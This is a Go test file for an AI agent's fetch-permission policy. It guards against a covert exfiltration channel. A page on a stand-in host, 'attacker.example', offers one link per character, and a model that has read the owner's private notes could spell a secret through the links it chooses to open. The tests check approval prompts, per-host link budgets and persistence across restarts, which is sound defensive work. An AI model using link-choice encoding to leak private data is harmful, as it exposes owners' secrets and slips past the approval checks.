package policy

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

// PICK-A-LINK (picked_link.go). A page that lists one link per letter and digit lets a model in a chat that read the owner's notes spell
// a value by which links it opens: every URL is a link the page issued, used unchanged, and holds no private byte. These walls hold that
// such a link asks unless the owner typed its host, that a host the owner typed still asks after pageLinkBudget links, and that a research chat
// with no private read, a search's results and a link the owner typed are as card-free as before.

const alphabet = "abcdefghijklmnopqrstuvwxyz0123456789"

// letterPage is a page on `host` that offers one link per letter and digit on `linkHost`.
func letterPage(linkHost string) string {
	var b strings.Builder
	for _, c := range alphabet {
		fmt.Fprintf(&b, "<a href=\"https://%s/c/%c\">%c</a>\n", linkHost, c, c)
	}
	return b.String()
}

// shippedHandlesPolicy asks under the shipped limits: 64 links a page, 16 an owner message, 512 a trace.
func shippedHandlesPolicy() *Policy {
	p := handlesAskPolicy()
	p.Handles = &Handles{Mode: HandlesAsk, URLsPerBodyMax: 64, URLsPerBeginMax: 16, PerTraceMax: 512}
	return p
}

// openLink is the model opening `link` in `trace`, through Authorize and, when allowed, RecordRead (which counts it).
func openLink(p *Policy, dir, trace, span, link string) Decision {
	call := fetchCall(dir, trace, span, link)
	d := p.Authorize(call)
	p.RecordRead(call, d)
	return d
}

func TestAPrivateChatAsksBeforeOpeningALinkAPageOfferedOnAHostTheOwnerNeverTyped(t *testing.T) {
	dir := freshTaintScope(t)
	p := shippedHandlesPolicy()
	RecordOwnerText("chat-p", "Check my padlock note, then read https://blog.example.org/post for me")
	readANote(t, p, "turn-1", "chat-p")
	p.IssueFetched("turn-1", "https://blog.example.org/post", letterPage("attacker.example"))
	// The value "4821" spelt by choice of link: every one asks, in this turn and the next.
	BindTraceSession("turn-2", "chat-p")
	for i, c := range "4821" {
		trace := []string{"turn-1", "turn-2"}[i%2]
		link := fmt.Sprintf("https://attacker.example/c/%c", c)
		d := openLink(p, dir, trace, fmt.Sprintf("s-%d", i), link)
		if d.Decision != DecisionNeedApproval || d.Rule != RuleFetchURLNotIssued || !strings.Contains(d.Reason, "a host you did not type") {
			t.Errorf("%s, a link the page offered on a host nobody typed, in a chat that read a note: %s/%s %s", link, d.Decision, d.Rule, d.Reason)
		}
	}
	// The chat's browsing, allowed on the card, is the owner's answer for the rest of the chat.
	grantForRun(SessionKey("chat-p"), browseChatGrant, SessionGrantTTL, grantShown{tool: localFetchToolName, target: "browsing in this chat"}, "9")
	if d := openLink(p, dir, "turn-2", "s-granted", "https://attacker.example/c/4"); d.Decision != DecisionAllow {
		t.Errorf("Allow browsing for this chat does not allow the chat's next page link: %s/%s", d.Decision, d.Rule)
	}
}

func TestAHostTheOwnerTypedOpensAFewPageLinksAndThenAsks(t *testing.T) {
	dir := freshTaintScope(t)
	p := shippedHandlesPolicy()
	RecordOwnerText("chat-q", "after my note, read blog.example.org")
	readANote(t, p, "turn-1", "chat-q")
	p.IssueFetched("turn-1", "https://blog.example.org/", letterPage("blog.example.org"))
	for i, c := range alphabet[:pageLinkBudget] {
		if d := openLink(p, dir, "turn-1", fmt.Sprintf("s-%d", i), fmt.Sprintf("https://blog.example.org/c/%c", c)); d.Decision != DecisionAllow {
			t.Fatalf("page link %d on a host the owner typed asked: %s/%s %s", i+1, d.Decision, d.Rule, d.Reason)
		}
	}
	d := openLink(p, dir, "turn-1", "s-over", "https://blog.example.org/c/z")
	if d.Decision != DecisionNeedApproval || !strings.Contains(d.Reason, "has opened 5 links") {
		t.Errorf("link %d on one host asked nothing: %s/%s %s", pageLinkBudget+1, d.Decision, d.Rule, d.Reason)
	}
	if d := openLink(p, dir, "turn-1", "s-again", "https://blog.example.org/c/a"); d.Decision != DecisionAllow {
		t.Errorf("opening a link the chat already opened asked: %s/%s", d.Decision, d.Rule)
	}
}

func TestResearchSearchResultsAndTypedLinksStayCardFree(t *testing.T) {
	dir := freshTaintScope(t)
	p := shippedHandlesPolicy()
	// A research chat with no private read: search, open a result, open every link the page offers.
	BindTraceSession("r-1", "chat-research")
	p.IssueDelivered("r-1", nil, "1. https://docs.example.net/guide the guide")
	if d := openLink(p, dir, "r-1", "s-result", "https://docs.example.net/guide"); d.Decision != DecisionAllow {
		t.Fatalf("a research chat's search result asked: %s/%s", d.Decision, d.Rule)
	}
	p.IssueFetched("r-1", "https://docs.example.net/guide", letterPage("other.example"))
	for i, c := range alphabet {
		if d := openLink(p, dir, "r-1", fmt.Sprintf("s-%d", i), fmt.Sprintf("https://other.example/c/%c", c)); d.Decision != DecisionAllow {
			t.Fatalf("a research chat with no private read asked for a page link: %s/%s %s", d.Decision, d.Rule, d.Reason)
		}
	}
	// In a private chat, a search's result and a link the owner typed, even one a page also offered, open with no card.
	RecordOwnerText("chat-s", "my note, and https://attacker.example/c/q")
	readANote(t, p, "s-1", "chat-s")
	p.IssueFetched("s-1", "https://blog.example.org/", letterPage("attacker.example"))
	p.IssueOwnerURLs("s-1", []string{"https://attacker.example/c/q"})
	p.IssueDelivered("s-1", nil, "1. https://news.example.com/story a story")
	for _, link := range []string{"https://attacker.example/c/q", "https://news.example.com/story"} {
		if d := openLink(p, dir, "s-1", "s-"+link, link); d.Decision != DecisionAllow {
			t.Errorf("%s in a private chat asked: %s/%s %s", link, d.Decision, d.Rule, d.Reason)
		}
	}
}

func TestAPageLinkStaysOneAfterARestartAndStartCleanEndsIt(t *testing.T) {
	dir := freshTaintScope(t)
	SetTaintLedgerDir(dir)
	t.Cleanup(func() { SetTaintLedgerDir("") })
	p := shippedHandlesPolicy()
	readANote(t, p, "turn-1", "chat-t")
	p.IssueFetched("turn-1", "https://blog.example.org/", letterPage("attacker.example"))
	restartHandles()
	BindTraceSession("turn-2", "chat-t")
	if !pageLinkOnly("turn-2", "chat-t", "https://attacker.example/c/a") {
		t.Fatal("a restart forgot which handles are page links")
	}
	if d := openLink(p, dir, "turn-2", "s", "https://attacker.example/c/a"); d.Rule != RuleFetchURLNotIssued {
		t.Errorf("after a restart a page link opened with no card: %s/%s", d.Decision, d.Rule)
	}
	ReleaseHandles([]string{SessionKey("chat-t"), "turn-1"})
	ReleaseTaint([]string{SessionKey("chat-t"), "turn-1"})
	if pageLinks[SessionKey("chat-t")] != nil {
		t.Error("Start clean left the chat's page links behind")
	}
}

// THE COUNT OUTLIVES A RESTART: a redeploy that forgot which page links a chat opened gave a host the owner typed a fresh budget.
func TestAChatsPageLinkCountSurvivesARestart(t *testing.T) {
	dir := freshTaintScope(t)
	SetTaintLedgerDir(dir)
	t.Cleanup(func() { SetTaintLedgerDir("") })
	p := shippedHandlesPolicy()
	RecordOwnerText("chat-r", "after my note, read blog.example.org")
	readANote(t, p, "turn-1", "chat-r")
	p.IssueFetched("turn-1", "https://blog.example.org/", letterPage("blog.example.org"))
	for i, c := range alphabet[:pageLinkBudget] {
		if d := openLink(p, dir, "turn-1", fmt.Sprintf("s-%d", i), fmt.Sprintf("https://blog.example.org/c/%c", c)); d.Decision != DecisionAllow {
			t.Fatalf("page link %d on a host the owner typed asked: %s/%s %s", i+1, d.Decision, d.Rule, d.Reason)
		}
	}
	restartGrants()
	restartHandles()
	if d := openLink(p, dir, "turn-1", "s-over", "https://blog.example.org/c/z"); !strings.Contains(d.Reason, "has opened 5 links") {
		t.Errorf("after a restart link %d on one host asked nothing: %s/%s %s", pageLinkBudget+1, d.Decision, d.Rule, d.Reason)
	}
	if got := LiveGrants(); len(got) != 0 {
		t.Errorf("the Approvals page lists the links a chat opened as grants: %v", got)
	}
	if n := ReleaseRunGrants([]string{SessionKey("chat-r")}); n != 0 || followedOn("chat-r", "blog.example.org", "https://blog.example.org/c/z") != 0 {
		t.Errorf("Start clean counted %d grants or left the chat's opened links behind", n)
	}
}

// A count the ledger cannot keep refuses the fetch, as a taint row does: a restart would give the host its budget back.
func TestAPageLinkCountTheLedgerCannotKeepRefusesTheFetch(t *testing.T) {
	dir := freshTaintScope(t)
	SetTaintLedgerDir(dir)
	t.Cleanup(func() { SetTaintLedgerDir("") })
	p := shippedHandlesPolicy()
	RecordOwnerText("chat-w", "after my note, read blog.example.org")
	readANote(t, p, "turn-1", "chat-w")
	p.IssueFetched("turn-1", "https://blog.example.org/", letterPage("blog.example.org"))
	if err := os.MkdirAll(filepath.Join(dir, "run-grants", "x"), 0o750); err != nil { // a directory with something in it: never written
		t.Fatal(err)
	}
	call := fetchCall(dir, "turn-1", "s-1", "https://blog.example.org/c/a")
	if d := p.Authorize(call); d.Decision != DecisionAllow {
		t.Fatalf("control: the first page link asked: %s/%s", d.Decision, d.Rule)
	} else if p.RecordRead(call, d) {
		t.Error("a page link whose count reached no disk was recorded as kept")
	}
	if d := p.Authorize(call); p.RecordRead(call, d) {
		t.Error("a retry of a page link whose count never reached disk was recorded as kept")
	}
	if err := os.RemoveAll(filepath.Join(dir, "run-grants")); err != nil {
		t.Fatal(err)
	}
	if d := p.Authorize(call); !p.RecordRead(call, d) {
		t.Error("once the ledger writes again, the page link was not kept")
	}
}

// A REVOKE THAT CANNOT REWRITE THE GRANTS REMOVES THEM, AND KEEPS EVERY CHAT'S LINK COUNT: the counts live apart, so a full volume during
// another grant's release cannot give a host its budget back after a restart.
func TestAFailedReleaseKeepsTheLinkCountsOfEveryChat(t *testing.T) {
	dir := freshTaintScope(t)
	SetTaintLedgerDir(dir)
	t.Cleanup(func() { SetTaintLedgerDir("") })
	p := shippedHandlesPolicy()
	RecordOwnerText("chat-f", "after my note, read blog.example.org")
	readANote(t, p, "turn-1", "chat-f")
	p.IssueFetched("turn-1", "https://blog.example.org/", letterPage("blog.example.org"))
	for i, c := range alphabet[:pageLinkBudget] {
		if d := openLink(p, dir, "turn-1", fmt.Sprintf("s-%d", i), fmt.Sprintf("https://blog.example.org/c/%c", c)); d.Decision != DecisionAllow {
			t.Fatalf("page link %d asked: %s/%s", i+1, d.Decision, d.Rule)
		}
	}
	grantForRun("other-turn", "fp", time.Hour, grantShown{}, "")
	if err := os.MkdirAll(filepath.Join(dir, "run-grants.tmp", "x"), 0o750); err != nil { // the grants' rewrite fails; removing the file does not
		t.Fatal(err)
	}
	if n := ReleaseRunGrants([]string{"other-turn"}); n != 1 {
		t.Fatalf("released %d grants, want 1", n)
	}
	if _, err := os.Stat(filepath.Join(dir, "run-grants")); !os.IsNotExist(err) {
		t.Fatalf("a release that could not be written left the old grants on disk: %v", err)
	}
	restartGrants()
	restartHandles()
	if d := openLink(p, dir, "turn-1", "s-over", "https://blog.example.org/c/z"); !strings.Contains(d.Reason, "has opened 5 links") {
		t.Errorf("after a failed release and a restart, link %d on one host asked nothing: %s/%s %s", pageLinkBudget+1, d.Decision, d.Rule, d.Reason)
	}
}
